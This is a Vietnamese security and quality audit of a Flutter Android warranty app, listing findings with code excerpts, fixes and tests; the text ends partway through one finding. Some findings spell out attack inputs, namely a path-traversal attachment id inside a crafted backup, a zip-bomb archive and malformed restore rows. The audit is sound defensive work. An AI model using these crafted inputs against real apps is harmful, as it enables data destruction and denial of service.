# AUDIT REPORT — Smart Warranty (Flutter, Android)

- Ngày audit: 2026-12-07 · Commit: `3e0ae43` (branch `main`, working tree sạch)
- Phạm vi: bảo mật, hiệu năng, bug hiện có, bug tiềm ẩn. Chỉ phân tích, không sửa mã nguồn.
- Mô hình đe dọa đã thống nhất: (a) máy mất/trộm; (b) file/input độc hại đi vào app (`.swbackup`, CSV, ảnh/PDF, barcode/QR, payload notification, nội dung từ CDN); (c) máy root/forensic — chỉ đánh giá phần DEK/Keystore/mã hóa; (d) người dùng tự bypass premium phía client — chấm Low/Info vì đúng thiết kế.
- Chuẩn để xác định bug logic: `docs/SYSTEM_DESIGN.md` (§4, §5, §6, §10, §11, §13, §15) và `docs/UI_UX_DESIGN.md`. Chỗ chính thiết kế chưa rõ được ghi "Suspected – cần quyết định".
- Cách làm: 6 agent quét song song 6 nhóm module, đọc code thật và mã nguồn plugin trong pub cache. Sau đó người tổng hợp tự đọc lại code của **mọi** finding High để tìm cách bác bỏ: cả 8 đứng vững, 1 finding được một agent chấm High đã hạ xuống Medium (BAK-01). Các finding trùng giữa module đã được gộp.

## 1. Tổng quan

| Severity | Số lượng |
|---|---|
| Critical | 0 |
| High | 8 |
| Medium | 17 |
| Low | 32 |
| **Tổng** | **57** |

Kết quả công cụ:
- `flutter analyze`: **No issues found** (159 s).
- `flutter test`: **1801 pass, 38 skip, 0 fail**. Phần skip gồm UI golden (chỉ so trên Linux) và test cần thiết bị.
- `flutter pub outdated`: chỉ lệch bản patch/minor — `csv` 8.0.0 → 8.0.2, `file_picker` 13.4.1 → 13.5.0, `sqlite3` 3.9.2 → 3.9.3; transitive `qr` 3.0.3 (latest 4.0.1), `xml` 7.0.1 (7.2.0), `cross_file` 0.3.5+5 (0.4.0) bị giới hạn bởi package cha. Không cần upgrade gấp.
- OSV-Scanner: máy local không có, không chạy. CI đã có `.github/workflows/osv.yml` quét `pubspec.lock` hằng tuần.

Lưu ý quan trọng: test xanh nhưng không bắt được REM-01 (fake store giữ nguyên `DateTime`), CORE-01 (chỉ lộ ở bản release đã shrink) và RPT-01 (golden chỉ dùng chữ Latin). Nên bổ sung test đi qua tầng thật cho các điểm này.

### Top 5 cần xử lý trước

1. **CORE-01** — Icon thông báo bị resource shrinker xóa khỏi bản prod release. Hệ quả: trên bản phát hành, plugin notification không khởi tạo được và **không reminder nào được lên lịch**, trong khi bản dev chạy bình thường. Sửa 1 file XML (S).
2. **CORE-02** — `flutter_secure_storage` mặc định `resetOnError: true`. Một lỗi Keystore tạm thời có thể khiến plugin tự xóa DEK, làm **mất vĩnh viễn** serial/hóa đơn/ghi chú/attachment. Sửa 4 chỗ khởi tạo (S), cần test nâng cấp.
3. **ATT-01 (+ RPT-03, temp CSV/backup)** — Bản rõ ảnh hóa đơn (còn EXIF/GPS), PDF, CSV, bản sao `.swbackup` nằm lại trong `cacheDir` ngoài `TempDirs`, vô hiệu hóa mã hóa per-file. Một thay đổi trong `TempDirs` + xóa file nguồn sau khi đọc (S).
4. **BAK-02 (+ BAK-01, BAK-03)** — Restore `.swbackup` không validate dữ liệu ở trust boundary: một row độc làm hỏng vĩnh viễn mọi danh sách item và lây qua backup sau; `attachment.id` cho phép path traversal; giải nén không giới hạn. Gom vào một đợt "validate restore" (M).
5. **REM-02 + REM-01** — Scheduler gỡ notification vừa hiện khỏi khay khi chạy lại sau giờ hẹn; Hoàn tác sau "Xong/Hoãn" không bao giờ có tác dụng. Đây là luồng giá trị cốt lõi của app (S–M).

## 2. Bảng tổng hợp

| ID | Severity | Category | Mô tả ngắn | File & dòng | Độ tin cậy |
|---|---|---|---|---|---|
| CORE-01 | High | Bug | Icon `ic_stat_shield` bị shrinker xóa → reminder không chạy trên bản prod | `android/app/build.gradle.kts:80-82`, `local_notification_gateway.dart:32` | Confirmed (artifact build) |
| CORE-02 | High | Security | `resetOnError: true` mặc định → plugin tự xóa DEK khi Keystore lỗi | `lib/bootstrap.dart:67` (+3 chỗ) | Confirmed; tần suất Suspected |
| BAK-02 | High | Security | Row độc trong `.swbackup` làm hỏng vĩnh viễn mọi danh sách item | `restore_service.dart:287-303` | Confirmed (tầng repo) |
| ATT-01 | High | Security | Bản rõ ảnh/PDF (EXIF/GPS) nằm lại trong `cacheDir` ngoài `TempDirs` | `system_attachment_picker.dart:18-83`, `temp_dirs.dart:9-23` | Confirmed |
| ATT-02 | High | Performance | Raster PDF nhiều trang không backpressure → OOM | `printing_pdf_rasterizer.dart:37-47` | Confirmed (code path); ngưỡng cần đo |
| REM-01 | High | Bug | Hoàn tác "Xong/Hoãn" luôn bị bỏ qua (so sánh `DateTime` UTC vs local) | `reminder_controller.dart:89-96` | Confirmed |
| REM-02 | High | Bug | Scheduler `cancel` notification vừa hiện / alarm đang bị Doze hoãn | `notification_scheduler.dart:67-73` | Confirmed; nhánh Doze Suspected |
| RPT-01 | High | Bug | PDF bảo hiểm hiện ô vuông cho chữ ngoài Latin và ₩ ₹ ₽ ฿ ₺ | `report_assembler.dart:88-92` | Confirmed (cmap font) |
| BAK-01 | Medium | Security | Path traversal qua `attachments[].id` khi restore | `restore_service.dart:65-80`, `attachment_store.dart:53,177` | Confirmed |
| BAK-03 | Medium | Security | Zip bomb: manifest/jsonl/file giải nén không giới hạn | `backup_reader.dart:176-183,256-273` | Confirmed |
| BAK-04 | Medium | Performance | Backup giải mã + băm mọi attachment trên main isolate | `drift_backup_source.dart:153-168` | Confirmed |
| BAK-05 | Medium | Performance | Restore mở lại ZIP + spawn isolate cho từng attachment (O(N²)) | `restore_service.dart:65-69,431-441` | Confirmed |
| CSV-01 | Medium | Performance | CSV import parse + dedupe trên main isolate | `csv_import_controller.dart:154-161` | Confirmed |
| ATT-03 | Medium | Bug | Lưu form: thêm tệp chạy trước xóa tệp → Free mất ảnh vừa thêm | `attachment_use_cases.dart:208-221` | Confirmed |
| ATT-04 | Medium | Potential Bug | Scan ghi đè rồi xóa draft "Thêm đồ" không hỏi | `scan_review_controller.dart:73-78,126` | Confirmed |
| ATT-05 | Medium | Bug | Giá: Infinity làm crash form; không có trần → `SUM` tràn số | `money_format.dart:28-37` | Confirmed |
| ATT-06 | Medium | Performance | Chi tiết/Home/Settings giải mã toàn bộ item mỗi lần stream phát | `item_detail_page.dart:100-112`, `premium_section.dart:31` | Confirmed; jank Suspected |
| ATT-07 | Medium | Potential Bug | OCR không giới hạn kích thước ảnh; ảnh 108 MP bị báo "hỏng" | `ocr_service.dart:57-70` | Confirmed / OOM Suspected |
| REM-03 | Medium | Bug | DB mở lỗi (in-memory) → hủy toàn bộ notification đã lên lịch | `lib/bootstrap.dart:81-94,182-188` | Confirmed |
| REM-04 | Medium | Bug | "Hoãn 7 ngày" kéo reminder chưa tới hạn về sớm hơn | `reminder_actions.dart:88-111` | Confirmed |
| LOCK-01 | Medium | Security | Rời app giữa lúc xác nhận tắt App Lock → app không tự khóa | `lock_controller.dart:67-78,98-108` | Confirmed (nhánh PIN) |
| RPT-02 | Medium | Bug | Reports giữ "hôm nay" từ lúc mở tab | `reports/providers.dart:19-23` | Confirmed |
| RPT-03 | Medium | Security | PDF/CSV đã share nằm lại `cache/share_plus`, kể cả sau wipe | `report_export_controller.dart:307-322` | Confirmed |
| SET-01 | Medium | Bug | Wipe lỗi một phần vẫn cho Cancel về app có DB đã đóng/xóa | `danger_zone.dart:60-79,128-130` | Confirmed |
| RPT-04 | Medium | Bug | Thẻ "Tổng giá trị" sắp theo minor thô giữa các tiền tệ | `drift_report_repository.dart:32-43` | Confirmed |
| CORE-03 | Low | Potential Bug | Snapshot `pre-v<N>` copy không giữ lock → có thể rách | `db_snapshots.dart:21-41` | Suspected |
| CORE-04 | Low | Security | CI: keystore base64 ở env cấp job, action pin bằng tag | `.github/workflows/ci.yml:44-47` | Confirmed |
| CORE-05 | Low | Security | `FORCE_PREMIUM` không bị khóa theo flavor | `lib/core/env.dart:9` | Confirmed |
| BAK-06 | Low | Bug | `sha256` lưu DB lấy theo `manifest.path`, không phải bytes thật | `backup_reader.dart:221-234` | Confirmed |
| BAK-07 | Low | Bug | Backup trùng ID/sai kiểu → "lỗi không rõ", gợi ý thử lại vô ích | `backup_reader.dart:219-226` | Confirmed |
| CSV-02 | Low | Security | CSV injection: cột `id`/`currency` không guard; bỏ sót tab/CR | `csv_exporter.dart:60,71` | Confirmed / tab-CR Suspected |
| CSV-03 | Low | Bug | Dedupe theo `id` phân biệt hoa thường | `csv_import_service.dart:40-43` | Confirmed |
| CSV-04 | Low | Bug | CSV UTF-16/ANSI bị biến dạng không cảnh báo | `csv_header_map.dart:333-334` | Confirmed |
| CSV-05 | Low | Bug | `_parseMinor` của CSV tràn số âm thầm | `csv_row_parser.dart:199-207` | Confirmed |
| ATT-08 | Low | Performance | Thumbnail không LRU, mỗi card một stream + giải mã main isolate | `home_page.dart:131-143` | Confirmed; tác động Suspected |
| ATT-09 | Low | Potential Bug | Barcode camera không giới hạn độ dài, không lọc ký tự điều khiển | `code_scan_page.dart:61-69` | Confirmed |
| ATT-10 | Low | Potential Bug | Camera ở dải đính kèm bỏ qua `CameraPermissionGate` | `attachment_strip.dart:383-391` | Suspected |
| ATT-11 | Low | Security | Đổi loại tệp ở viewer bỏ qua giới hạn Free | `attachment_viewer_page.dart:308-334` | Confirmed |
| ATT-12 | Low | Security | Serial copy vào clipboard không đánh dấu nhạy cảm | `item_serial_row.dart:20-27` | Confirmed |
| ATT-13 | Low | Security | Tệp ≥10 MB giải mã ra đĩa rồi vẫn đọc toàn bộ vào RAM | `attachment_use_cases.dart:320-336` | Confirmed |
| ATT-14 | Low | Performance | Parse hóa đơn trên main isolate, compile RegExp mỗi dòng | `receipt_dates.dart:48-82` | Confirmed; tác động Suspected |
| REM-05 | Low | Bug | Hai notification cùng một đồ trong cùng ngày | `notification_plan.dart:107-138` | Confirmed |
| REM-06 | Low | Bug | Gateway giữ timezone/nhãn/channel suốt đời process | `local_notification_gateway.dart:35-74` | Confirmed (code) |
| REM-07 | Low | Potential Bug | Reminder có giờ hẹn hôm nay đã qua thì không bao giờ báo | `notification_plan.dart:97-98` | Confirmed; cần quyết định |
| REM-08 | Low | Bug | Lỗi DB khi lưu reminder làm form kẹt "đang lưu" | `reminder_form_page.dart:162-185` | Confirmed |
| LOCK-02 | Low | Security | Timeout khóa dùng đồng hồ tường | `lock_controller.dart:107,110-119` | Confirmed |
| LOCK-03 | Low | Bug | Back khi đang khóa điều khiển navigator bị ẩn | `lock_gate.dart:55-65` | Confirmed |
| LOCK-04 | Low | Security | Flutter deep linking mặc định bật trên activity exported | `AndroidManifest.xml:31-52` | Confirmed (code path) |
| SUP-01 | Low | Bug | Lỗi ghi cache support directory làm mất bản cũ | `support_loader.dart:56-82` | Confirmed |
| PAY-01 | Low | Potential Bug | `productAlreadyPurchasedError` báo "Mua thất bại" | `revenuecat_gateway.dart:58-63` | Suspected |
| PAY-02 | Low | Potential Bug | Grace 3 ngày (ADR-11) vô hiệu khi SDK phát CustomerInfo cũ | `entitlement_service.dart:74-78,140-148` | Suspected – cần quyết định |
| SET-02 | Low | Bug | ComfortPreview phóng chữ hai lần | `comfort_preview.dart:18-30` | Confirmed |
| RPT-05 | Low | Bug | Breakdown Reports không cập nhật khi đổi tên phòng/danh mục | `drift_report_repository.dart:15-18` | Confirmed |
| APP-01 | Low | Bug | Locale "theo thiết bị" chỉ xét ngôn ngữ ưu tiên đầu | `app.dart:62-66` | Confirmed |
| SET-03 | Low | Bug | Diagnostics định dạng ngày theo en_US | `diagnostics_page.dart:44` | Confirmed |
| HH-01 | Low | Bug | Xóa thành viên đếm cả item trong Thùng rác | `drift_member_repository.dart:74-80` | Confirmed |
| SET-04 | Low | Potential Bug | DB lỗi: Settings vẫn cho ghi vào DB tạm in-memory | `settings_page.dart:233-247` | Suspected |

## 3. Chi tiết từng issue

Đường dẫn trong bảng ở mục 2 được rút gọn; mục 3 ghi đường dẫn đầy đủ từ gốc repo.

### 3.1 Module: Core (DB, crypto, files, bootstrap), Android native & build, CI

#### CORE-01 — Icon thông báo `ic_stat_shield` bị resource shrinker xóa khỏi bản prod release → không reminder nào được lên lịch
- Severity: High · Category: Bug · Confidence: Confirmed trên artifact build local (tự kiểm: `build/app/outputs/mapping/prodRelease/resources.txt:3084` ghi `drawable:ic_stat_shield:2131230886 is not reachable.`; `resources.arsc` của `app-prod-release.apk` (06/12) không chứa chuỗi `ic_stat_shield`, trong khi `ic_launcher` có; repo không có `res/raw/keep.xml`). Chưa chạy bản release trên máy thật.
- Vị trí: `android/app/build.gradle.kts:80-82`; `lib/features/reminders/data/local_notification_gateway.dart:32`, `:52-55`, `:131`; `android/app/src/main/res/drawable/ic_stat_shield.xml`
```kotlin
release {
    isMinifyEnabled = true
    isShrinkResources = true
```
```dart
static const _icon = 'ic_stat_shield';
await _plugin.initialize(settings: const InitializationSettings(
  android: AndroidInitializationSettings(_icon)), ...);
```
- Kịch bản lỗi: tên icon chỉ nằm trong Dart AOT (không có trong dex/XML) nên shrinker coi là không dùng và xóa. Lúc chạy `getIdentifier` trả 0, plugin trả lỗi `invalid_icon` (`FlutterLocalNotificationsPlugin.java:1460-1466`, `:1897`) → `_ensureReady()` ném lỗi ở mọi lần gọi → trên bản Play không reminder nào được lên lịch, không notification nào hiện. Bản dev/debug không shrink nên test thủ công không lộ lỗi.
- Đã kiểm tra nơi khác: không có `tools:keep`; `proguard-rules.pro` không giữ được resource.
- Cách sửa: thêm `android/app/src/main/res/raw/keep.xml`:
```xml
<resources xmlns:tools="http://schemas.android.com/tools"
    tools:keep="@drawable/ic_stat_shield" />
```
- Cách test: build `--flavor prod` release → `resources.txt` không còn "not reachable" cho icon; `aapt2 dump resources app-prod-release.apk | grep ic_stat_shield` có kết quả; cài bản release, tạo reminder đến hạn sau 1 phút. Nên thêm bước CI assert resource còn trong APK.
- Effort: S

#### CORE-02 — `FlutterSecureStorage()` dùng mặc định `resetOnError: true`: plugin tự xóa DEK khi Keystore lỗi
- Severity: High · Category: Security (mất dữ liệu) · Confidence: Confirmed về mặc định và nhánh xóa (tự kiểm `flutter_secure_storage-11.2.0/lib/options/android_options.dart:51` `bool resetOnError = true`; 4 chỗ tạo storage đều `const FlutterSecureStorage()`). Suspected về tần suất: cần kiểm lỗi Keystore tạm thời trên máy đích có bị map thành `InvalidKeyException`/`BadPaddingException` lúc `Cipher.init` không.
- Vị trí: `lib/bootstrap.dart:67`; `lib/features/reminders/background_task.dart:81`; `lib/features/settings/providers.dart:81`, `:91`; `lib/core/crypto/key_manager.dart:17-25`. Plugin: `FlutterSecureStorage.java:55-71` (read lỗi → `handleStorageError` → `delete(key)` → retry trả null), `:421-427` → `handleKeyMismatch` → `deleteAllDataAndKeys` (`:1061`, `:1081-1111`)
```dart
final stored = await _storage.read(key: _dekKey);
if (stored != null) return Ok(base64Decode(stored));
if (dbExists) return const Err(KeyMissingFailure('DEK missing'));
```
- Kịch bản lỗi: Keystore trả lỗi tạm thời khi unwrap (sau OTA, lỗi OEM, lúc boot; cũng có thể xảy ra trong job nền) → plugin xóa key Keystore và `dek_v1`, `read` trả `null` → `KeyManager` trả `KeyMissingFailure` thay vì `CryptoFailure` → Home hiện "Mất khóa" thay vì "Khởi động lại" → serial, invoice, notes và toàn bộ attachment mất vĩnh viễn (trừ khi có `.swbackup`). Thiết kế §11 (`openFailureOf`) phân biệt "Keystore không trả lời" với "mất khóa"; mặc định của plugin vô hiệu hóa phân biệt đó.
- Cách sửa: một hằng dùng chung thay cho 4 chỗ (thuật toán mặc định giữ nguyên nên DEK cũ vẫn đọc được — xác nhận bằng test nâng cấp):
```dart
const dekStorage = FlutterSecureStorage(
  aOptions: AndroidOptions(resetOnError: false),
);
```
- Cách test: emulator root, sửa giá trị `dek_v1` trong `shared_prefs/FlutterSecureStorage.xml`, mở app → ra `openFailure` (restart) và file prefs không bị xóa. Test nâng cấp: cài bản cũ, nâng lên, field vẫn giải mã được.
- Effort: S

#### CORE-03 — Snapshot `pre-v<N>` copy file khi không giữ lock SQLite: có thể ra snapshot rách
- Severity: Low · Category: Potential Bug · Confidence: Suspected (cần test 2 isolate cùng mở DB ngay sau nâng cấp)
- Vị trí: `lib/core/db/db_snapshots.dart:21-41`; `lib/core/db/open_database.dart:15-32`
```dart
final version = _readVersion();
if (version == 0 || version >= schemaVersion) return;
...
await dbFile.copy(temp.path);
await temp.rename(target.path);
```
- Kịch bản lỗi: sau update, UI isolate và job nền (hoặc action notification) cùng vào `takeBeforeMigration`. B chụp xong, mở Drift và COMMIT migration; cùng lúc A đang `copy` không lock rồi `rename` đè lên snapshot tốt của B. Snapshot rách chỉ lộ ra khi DB hỏng và người dùng chọn khôi phục snapshot.
- Đã kiểm tra nơi khác: migration có `BEGIN IMMEDIATE` (`app_database.dart:40`) nhưng bước copy nằm ngoài.
- Cách sửa: trong `takeBeforeMigration` mở sqlite3, `BEGIN IMMEDIATE` (busy wait), đọc lại `user_version`, copy, `ROLLBACK`; hoặc dùng `VACUUM INTO`/backup API của `sqlite3`.
- Cách test: một isolate giữ `BEGIN IMMEDIATE` và ghi nhiều page, isolate kia gọi `takeBeforeMigration` → snapshot qua `PRAGMA integrity_check`.
- Effort: S

#### CORE-04 — CI: keystore base64 lộ cho mọi step, action pin bằng tag
- Severity: Low · Category: Security · Confidence: Confirmed
- Vị trí: `.github/workflows/ci.yml:44-47`, `:26`, `:50`, `:54`
```yaml
build:
  env:
    KEYSTORE_BASE64: ${{ secrets.ANDROID_KEYSTORE_BASE64 }}
  steps:
    - uses: subosito/flutter-action@v2
```
- Kịch bản lỗi: env cấp job đi vào mọi step, kể cả action bên thứ ba; tag `v2` bị chiếm quyền có thể lấy upload keystore. Mật khẩu chỉ nằm trong step build và Play App Signing cho reset upload key → Low.
- Đã kiểm tra nơi khác: `permissions: contents: read` đúng; keystore xóa ở `if: always()`; PR không có secret.
- Cách sửa: chuyển `KEYSTORE_BASE64` vào `env` của riêng step "Prepare the keystore"; pin action theo commit SHA (`subosito/flutter-action@<sha> # v2`).
- Cách test: chạy `env` trong một step khác, biến không xuất hiện.
- Effort: S

#### CORE-05 — `FORCE_PREMIUM` không bị khóa theo flavor
- Severity: Low · Category: Security (mức d) · Confidence: Confirmed (hiện `env/prod.json` không đặt biến này)
- Vị trí: `lib/bootstrap.dart:125`; `lib/core/env.dart:9`
```dart
gateway: Env.forcePremium ? DebugPremiumGateway() : RevenueCatGateway(),
```
- Kịch bản lỗi: lỡ build prod với `--dart-define=FORCE_PREMIUM=true` (copy lệnh từ dev) → mọi người dùng thành Premium.
- Cách sửa: `static const forcePremium = isDevFlavor && bool.fromEnvironment('FORCE_PREMIUM');`
- Cách test: build prod có define → không Premium.
- Effort: S

> Ghi chú trùng lặp: phát hiện "thumbnail giải mã trên UI isolate, không LRU" của module này trùng ATT-08; "path traversal qua `attachment.id`" trùng BAK-01 (đã gộp).

**Điểm tốt đã xác nhận (module 3.1):** `allowBackup=false`, `fullBackupContent=false`, `dataExtractionRules` loại mọi domain cho cloud và device-transfer; cleartext bị cấm ở manifest và network config; chỉ `MainActivity` export, receiver plugin `exported=false`; release bật R8 + `--obfuscate`, không `debuggable`, Gradle chặn release thiếu chữ ký, chưa từng commit keystore; field AES-256-GCM nonce ngẫu nhiên 96 bit, AAD `table:column:rowId`; file chia chunk 64 KB, AAD gồm id/index/cờ last, chunk size trong header giới hạn 1 MiB; HKDF tách file key và serial-hash key, serial hash là HMAC có khóa; `KeyManager` không tạo DEK mới khi DB đã tồn tại; migration v1→v6 trong một `BEGIN IMMEDIATE`, có SchemaVerifier cho mọi version; không có SQL nối chuỗi từ input; marker restore snapshot kiểm bằng regex, swap chịu được crash giữa 2 lần rename; error stamp chỉ lưu thời điểm + `runtimeType`, không có log sink; PBKDF2 native chạy executor riêng và xóa `char[]` mật khẩu; `env/*.json` chỉ có public SDK key (`goog_`) và URL https, không secret trong `assets/`.

### 3.2 Module: Backup (`.swbackup`) & CSV

#### BAK-01 — Path traversal qua `attachments[].id` khi restore: ghi đè/xóa file `.enc` ngoài thư mục attachments
- Severity: Medium · Category: Security · Confidence: Confirmed (tự kiểm `restore_service.dart:67-74` lấy `a['id'] as String` thẳng vào `put`; `attachment_store.dart:53`, `:177` ghép path không normalize/`isWithin`; không có regex UUID trong `features/backup`). Hai agent độc lập cùng báo; một agent chấm High, sau khi phản biện hạ còn Medium vì phá hóa đơn cụ thể cần người dùng restore file do kẻ xấu đưa **và** kẻ xấu biết UUID nạn nhân.
- Vị trí: `lib/features/backup/application/restore_service.dart:65-80`, `:147-148`; `lib/features/backup/application/backup_reader.dart:219-233`; `lib/core/files/attachment_store.dart:53-58`, `:115-120`, `:177`
```dart
final id = a['id'] as String;                     // từ data/attachments.jsonl, không kiểm
final bytes = await _readInWorker(zip, 'files/$id');
final put = await s.value.put(id, bytes, processed.value.thumbnail);
// attachment_store.dart
final blobPath = staged ? 'staging/$id.enc' : 'attachments/$id.enc';
File _file(String relative) => File(p.join(root.path, relative));
```
- Kịch bản lỗi: backup độc (người dùng được dụ restore kèm mật khẩu của kẻ xấu) có `id = "../attachments/<uuid nạn nhân>"`, entry ZIP `files/../attachments/<uuid>` chứa PDF tối thiểu (`%PDF-`), manifest khớp hash (`archive` 4.7.1 không chuẩn hóa tên entry). `put` ghi đè blob thật với cipherId khác → hóa đơn gốc không đọc được nữa. Biến thể: thêm reminder trùng id cho transaction fail → `storeValue.delete(written)` xóa luôn file nạn nhân. Không cần UUID vẫn rải được file `.enc` vào thư mục app ghi được; `sweepOrphans` không dọn chúng.
- Đã kiểm tra nơi khác: CSV import có regex UUID (`csv_import_service.dart:40`), restore thì không; `localAttachments.contains` so chuỗi thô.
- Cách sửa: validate mọi id là UUID tại biên (`_inspect`/`_plan`) + chốt chặn trong `AttachmentStore`:
```dart
File _file(String relative) {
  final f = p.normalize(p.join(root.path, relative));
  if (!p.isWithin(root.path, f)) throw const FileSystemException('outside root');
  return File(f);
}
```
  Làm tương tự cho `target` trong `readToCache`.
- Cách test: `AttachmentStore.put('../x', …)` → `Err`, không tạo file ngoài root; `RestoreService.apply` với id `../attachments/<id có sẵn>` → bị từ chối, bytes file có sẵn không đổi.
- Effort: S

#### BAK-02 — Row độc trong backup làm hỏng vĩnh viễn mọi danh sách item (Home, CSV export/import) và lây qua backup sau
- Severity: High · Category: Security / Potential Bug · Confidence: Confirmed ở tầng repository (tự kiểm `restore_service.dart:287-293` dựng `ItemRow.fromJson({...j, ...})` không validate). Cần kiểm UI Home hiện lỗi hay trắng khi stream lỗi.
- Vị trí: `lib/features/backup/application/restore_service.dart:287-303`; `lib/features/items/data/drift_item_repository.dart:349-352`, `:572-606`
```dart
final row = ItemRow.fromJson({...j, ...});   // không validate giá trị
// drift_item_repository._build
reminderOffsetsOverride: row.reminderOffsetsOverride == null ? null
    : (jsonDecode(row.reminderOffsetsOverride!) as List).cast<int>(),
createdAt: ms(row.createdAt),
purchaseDate: ... fromEpochDay(row.purchaseDate!)
```
- Kịch bản lỗi: backup có 1 item với `reminderOffsetsOverride: "x"`, hoặc `createdAt: 9e15`, hoặc `purchaseDate: 1e9` → `fromJson` nhận (cột TEXT/INT không CHECK) → mọi `_toItems` ném `FormatException`/`RangeError` → `watchAll`, list Home, CSV export, `_dedupe` của CSV import đều lỗi ở mọi lần mở app. Người dùng không mở được item để xóa; lối thoát duy nhất là "Xóa toàn bộ". Backup tiếp theo chép nguyên row độc → lây sang máy khác. `validateItem` (độ dài, currency `^[A-Z]{3}$`, months 0..600) không bao giờ chạy cho dữ liệu restore.
- Đã kiểm tra nơi khác: settings restore parse phòng thủ (`ReminderSettings._parseOffsets`); `_toItemLenient` chỉ lenient với field mã hóa.
- Cách sửa: trong `_plan` dựng `Item` thử từ row (cùng logic `_build`), chạy `validateItem`, kiểm `reminderOffsetsOverride` parse được `List<int>`; row lỗi thì bỏ qua (đếm `skipped`) hoặc từ chối cả backup. Phòng thủ thêm trong `_build`:
```dart
List<int>? _offsets(String? raw) {
  try { return (jsonDecode(raw!) as List).map((e) => e as int).toList(); }
  catch (_) { return null; }
}
```
- Cách test: restore backup có item `reminderOffsetsOverride: "x"` và `createdAt: 9000000000000000` → bị từ chối/bỏ qua, `itemRepository.watchAll().first` vẫn trả list.
- Effort: M

#### BAK-03 — Zip bomb: manifest, jsonl và từng file được giải nén không giới hạn kích thước
- Severity: Medium · Category: Security / Performance · Confidence: Confirmed (`archive` 4.7.1 chỉ giới hạn inflate theo `uncompressedSize` khai báo, tới ~4 GB, ZIP64 còn lớn hơn)
- Vị trí: `lib/features/backup/application/backup_reader.dart:176-183`, `:226`, `:256-273`; `lib/features/backup/application/restore_service.dart:434-441`
```dart
manifest = jsonDecode(utf8.decode(manifestFile.readBytes()!)) as Map<String, dynamic>;
final bytes = archive.findFile(entry['path'] as String)?.readBytes();
for (final line in const LineSplitter().convert(utf8.decode(f.readBytes()!)))
```
- Kịch bản lỗi: `data/items.jsonl` deflate ~4 MB khai báo 4 GB → `readBytes` + `utf8.decode` + `jsonDecode` trong worker → OOM, process bị kill (isolate cùng group dùng chung heap nên UI cũng chết). Tương tự với hàng triệu dòng jsonl: `_plan` và một transaction khổng lồ chạy trên main isolate. Không persist (`restore/` được dọn lúc khởi động).
- Đã kiểm tra nơi khác: `maxFrameLength`/`maxIterations` chỉ giới hạn lớp cipher; `processor.process` từ chối >25 MB nhưng chỉ **sau** `readBytes`.
- Cách sửa: kiểm `ArchiveFile.size` trước `readBytes` và đặt trần số dòng/số entry:
```dart
if (manifestFile.size > 8 << 20) throw const _Rejected(RestoreError.corrupted);
if (f.size > 256 << 20) throw const _Rejected(RestoreError.corrupted); // jsonl
final file = archive.findFile('files/$id');
if (file == null || file.size > maxAttachmentBytes) { corrupted.add(id); continue; }
```
- Cách test: zip có `data/items.jsonl` 300 MB số 0 (deflate), mã hóa bằng `BackupCipher` → `open` trả `RestoreError.corrupted` mà không cấp phát lớn.
- Effort: S

#### BAK-04 — Backup giải mã mọi attachment (AES-GCM pure Dart) và băm SHA-256 trên main isolate
- Severity: Medium · Category: Performance · Confidence: Confirmed (không có `cryptography_flutter`; `openRead` không dùng isolate)
- Vị trí: `lib/features/backup/data/drift_backup_source.dart:153-168`; `lib/core/files/attachment_store.dart:98-99`; `lib/features/backup/application/backup_writer.dart:291-302`
```dart
yield* store.value.openRead(file.id, file.blobPath);   // cipher.decrypt trên main isolate
...
onBytes: (piece) { hash.add(piece); size += piece.length; },
```
- Kịch bản lỗi: backup Premium 1 GB → toàn bộ giải mã AES-GCM + SHA-256 chạy trên UI isolate (worker chỉ làm zip + mã hóa lớp ngoài) → UI giật hàng chục giây, thanh tiến trình và nút Hủy khó phản hồi. Lệch §6.6 ("chạy trong isolate"); chính `AttachmentStore.readBytes` có comment thừa nhận 25 MB AES pure Dart cần worker.
- Cách sửa: truyền `await cipher.detached()` và danh sách `(id, blobPath)` vào `BackupInit`; worker tự đọc, giải mã, băm, ghi entry; main chỉ nhận progress.
- Cách test: integration với 200 MB attachment, đo `FrameTiming`; unit test `BackupWriter` vẫn ra backup giống cũ.
- Effort: M

#### BAK-05 — Restore mở lại ZIP và spawn isolate cho từng attachment (O(N²))
- Severity: Medium · Category: Performance · Confidence: Confirmed
- Vị trí: `lib/features/backup/application/restore_service.dart:65-69`, `:431-441`
```dart
final bytes = await _readInWorker(zip, 'files/$id');
Future<Uint8List?> _readInWorker(String zip, String name) => Isolate.run(() => _readEntry(zip, name));
return ZipDecoder().decodeStream(input).findFile(name)?.readBytes();
```
- Kịch bản lỗi: N attachment → N lần spawn isolate và N lần parse central directory N entry, cộng `process()` và `put()` mỗi cái một isolate; 2.000 file → overhead lớn chồng lên việc hash toàn bộ ở `_inspect` (đọc mọi file lần thứ hai).
- Cách sửa: một worker decode ZIP một lần rồi duyệt các attachment (đọc, `process`, mã hóa bằng cipher detached), gửi progress qua `SendPort`.
- Cách test: đo thời gian restore 1.000 attachment nhỏ trước/sau.
- Effort: M

#### CSV-01 — CSV import parse và dedupe trên main isolate
- Severity: Medium · Category: Performance · Confidence: Confirmed; mức giật cần đo với file 5 MB
- Vị trí: `lib/features/csv/application/csv_import_controller.dart:154-161`; `lib/features/csv/application/csv_import_service.dart:100-105`, `:148-166`, `:182-186`
```dart
analysis = analyzeCsv(file.bytes);              // đồng bộ, main isolate
final parsed = _parse(analysis, ...);           // regex mỗi dòng
for (final item in await items.watchAll().first) await _dedupeKey(crypto, item),
```
- Kịch bản lỗi: file 5 MB (~50k dòng): `utf8.decode`, CSV decode, `parseCsvRow` chạy đồng bộ → đơ UI vài giây. `_import` chạy lại toàn bộ (parse + HMAC mọi item cũ và mới) ở mỗi lần preview, khi entitlement đổi và khi Save. Lệch NFR "CSV lớn chạy trong `Isolate.run`".
- Cách sửa: `analysis = await Isolate.run(() => analyzeCsv(bytes));`, đưa `_parse` vào isolate (hàm thuần); cache `knownKeys` giữa các lần dry run.
- Cách test: benchmark CSV 50k dòng.
- Effort: S

#### BAK-06 — `sha256` lưu DB lấy từ entry theo `manifest.path`, không phải bytes thực sự được restore
- Severity: Low · Category: Bug (lệch §6.6) · Confidence: Confirmed
- Vị trí: `lib/features/backup/application/backup_reader.dart:221-234`; `restore_service.dart:68`, `:89`
```dart
final bytes = archive.findFile(entry['path'] as String)?.readBytes();  // _inspect
final bytes = await _readInWorker(zip, 'files/$id');                   // apply
'sha256': session.usableFiles[id],
```
- Kịch bản lỗi: manifest trỏ `path` vào entry A có hash khớp, còn `files/<id>` chứa bytes B → B được restore không kiểm hash, DB ghi hash của A. `put` đã trả `stored.sha256` thật nhưng bị bỏ qua.
